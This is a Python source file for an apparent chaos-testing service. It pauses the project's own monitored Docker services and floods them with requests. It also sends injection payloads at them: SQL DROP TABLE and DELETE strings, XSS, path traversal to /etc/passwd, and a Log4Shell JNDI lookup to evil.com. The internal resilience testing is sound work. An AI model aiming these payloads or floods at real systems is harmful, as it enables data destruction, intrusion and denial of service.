import asyncio
import json
import logging
import time
from datetime import datetime, timezone

import httpx

from configs.redis import get_redis
from configs.settings import settings
from schemas.compromiser_schemas import CompromiseMode, ServiceStatusResponse
from shared.constants.monitored_services import MONITORED_SERVICES, MonitoredService, get_service_by_name
from shared.exceptions.base_exceptions import NotFoundError, ValidationError

from helpers.docker_chaos import DockerChaos

logger = logging.getLogger(__name__)

CHAOS_KEY_PREFIX = "chaos:compromised:"
ACTIVE_TASKS: dict[str, asyncio.Task] = {}
DOCKER_CHAOS = DockerChaos()


class CompromiseService:
    async def list_services(self) -> list[ServiceStatusResponse]:
        redis = get_redis()
        items: list[ServiceStatusResponse] = []

        async with httpx.AsyncClient(timeout=settings.ping_timeout_seconds) as client:
            for service in MONITORED_SERVICES:
                compromised_raw = await redis.get(f"{CHAOS_KEY_PREFIX}{service.name}")
                compromised = compromised_raw is not None
                mode = None
                compromised_at = None
                if compromised_raw:
                    payload = json.loads(compromised_raw)
                    mode = payload.get("mode")
                    compromised_at = payload.get("started_at")

                reachable, response_ms = await self._probe(client, service)
                items.append(
                    ServiceStatusResponse(
                        name=service.name,
                        display_name=service.display_name,
                        port=service.port,
                        base_url=service.base_url,
                        compromised=compromised,
                        compromise_mode=mode,
                        compromised_at=compromised_at,
                        reachable=reachable,
                        response_ms=response_ms,
                    )
                )
        return items

    async def compromise(self, name: str, mode: CompromiseMode) -> dict:
        service = get_service_by_name(name)
        if service is None:
            raise NotFoundError(f"Service '{name}' not found")

        redis = get_redis()
        key = f"{CHAOS_KEY_PREFIX}{service.name}"
        if await redis.get(key):
            raise ValidationError(f"{service.display_name} is already compromised")

        started_at = datetime.now(timezone.utc).isoformat()
        await redis.set(
            key,
            json.dumps({"mode": mode.value, "started_at": started_at}),
        )

        task = asyncio.create_task(self._run_attack(service, mode))
        ACTIVE_TASKS[service.name] = task

        try:
            await DOCKER_CHAOS.pause_service(service)
        except Exception as exc:
            logger.warning("Could not pause %s via Docker: %s", service.name, exc)

        return {
            "name": service.name,
            "mode": mode.value,
            "message": f"{service.display_name} is under {mode.value} attack",
            "compromised": True,
        }

    async def restore(self, name: str) -> dict:
        service = get_service_by_name(name)
        if service is None:
            raise NotFoundError(f"Service '{name}' not found")

        redis = get_redis()
        key = f"{CHAOS_KEY_PREFIX}{service.name}"
        if not await redis.get(key):
            raise ValidationError(f"{service.display_name} is not compromised")

        await redis.delete(key)
        task = ACTIVE_TASKS.pop(service.name, None)
        if task and not task.done():
            task.cancel()
            try:
                await task
            except asyncio.CancelledError:
                pass

        try:
            await DOCKER_CHAOS.unpause_service(service)
        except Exception as exc:
            logger.warning("Could not unpause %s via Docker: %s", service.name, exc)

        return {
            "name": service.name,
            "message": f"{service.display_name} attack stopped",
            "compromised": False,
        }

    async def _probe(
        self, client: httpx.AsyncClient, service: MonitoredService
    ) -> tuple[bool, float | None]:
        url = f"{service.base_url}{service.health_path}"
        started = time.perf_counter()
        try:
            response = await client.get(url)
            elapsed = (time.perf_counter() - started) * 1000
            return response.status_code < 500, round(elapsed, 1)
        except httpx.HTTPError:
            return False, None

    async def _run_attack(self, service: MonitoredService, mode: CompromiseMode) -> None:
        redis = get_redis()
        key = f"{CHAOS_KEY_PREFIX}{service.name}"
        try:
            while await redis.get(key):
                if mode in (CompromiseMode.LOAD, CompromiseMode.BOTH):
                    await self._load_attack(service)
                if mode in (CompromiseMode.INJECTION, CompromiseMode.BOTH):
                    await self._injection_attack(service)
                await asyncio.sleep(0.5)
        except asyncio.CancelledError:
            raise
        except Exception:
            logger.exception("Attack loop failed for %s", service.name)

    async def _load_attack(self, service: MonitoredService) -> None:
        urls = [f"{service.base_url}{path}" for path in service.probe_paths]

        async def hammer(url: str) -> None:
            async with httpx.AsyncClient(timeout=2.0) as client:
                for _ in range(settings.load_requests_per_burst // len(urls)):
                    try:
                        await asyncio.gather(
                            *[client.get(url) for _ in range(settings.load_concurrency)],
                            return_exceptions=True,
                        )
                    except Exception:
                        pass

        await asyncio.gather(*[hammer(url) for url in urls], return_exceptions=True)

    async def _injection_attack(self, service: MonitoredService) -> None:
        payloads = [
            {"q": "' OR 1=1--", "filter": "'; DROP TABLE users;--"},
            {"email": "<script>alert('xss')</script>@test.com", "password": "../../etc/passwd"},
            {"tenant_id": "00000000-0000-0000-0000-000000000000'; DELETE FROM tenants;--"},
            {"query": "{{7*7}}", "prompt": "${jndi:ldap://evil.com/a}"},
        ]
        headers = {
            "X-Forwarded-For": "127.0.0.1' OR '1'='1",
            "User-Agent": "' UNION SELECT * FROM users--",
            "X-Inject": "<img src=x onerror=alert(1)>",
        }
        paths = [
            service.health_path,
            "/ready",
            "/api/v1/auth/login",
            "/api/v1/users/me",
            "/api/v1/documents",
            "/api/v1/ai/retrieve",
            "/api/v1/notifications",
        ]

        async with httpx.AsyncClient(timeout=2.0) as client:
            tasks = []
            for path in paths[: settings.injection_burst_size]:
                url = f"{service.base_url}{path}"
                for payload in payloads:
                    tasks.append(client.post(url, json=payload, headers=headers))
                    tasks.append(client.get(url, params=payload, headers=headers))
            await asyncio.gather(*tasks, return_exceptions=True)
